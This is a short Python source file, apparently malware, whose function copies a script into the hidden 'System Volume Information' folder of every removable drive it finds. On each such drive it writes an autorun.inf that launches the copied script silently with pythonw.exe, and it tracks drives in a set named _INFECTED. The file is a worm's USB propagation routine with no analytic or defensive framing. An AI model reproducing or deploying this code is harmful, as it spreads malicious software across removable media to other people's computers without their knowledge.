import os, sys, threading, time

_INFECTED = set()

def spread_once(src_path):
    import ctypes as ct
    drives = [chr(d) + ':\\' for d in range(ord('A'), ord('Z')+1) if os.path.exists(chr(d) + ':\\')]
    for drive in drives:
        dtype = ct.windll.kernel32.GetDriveTypeW(drive)
        if dtype in (2,) and drive not in _INFECTED:
            dst_py = os.path.join(drive, "System Volume Information", "svc.pyw")
            dst_autorun = os.path.join(drive, "autorun.inf")
            import shutil as _sh
            if os.path.isfile(src_path) and not os.path.isfile(dst_py):
                _sh.copy2(src_path, dst_py)
            if not os.path.isfile(dst_autorun):
                with open(dst_autorun, "w") as f:
                    f.write("[AutoRun]\n")
                    f.write("open=pythonw.exe \"System Volume Information\\svc.pyw\"\n")
                    f.write("UseAutoPlay=1\n")
            _INFECTED.add(drive)
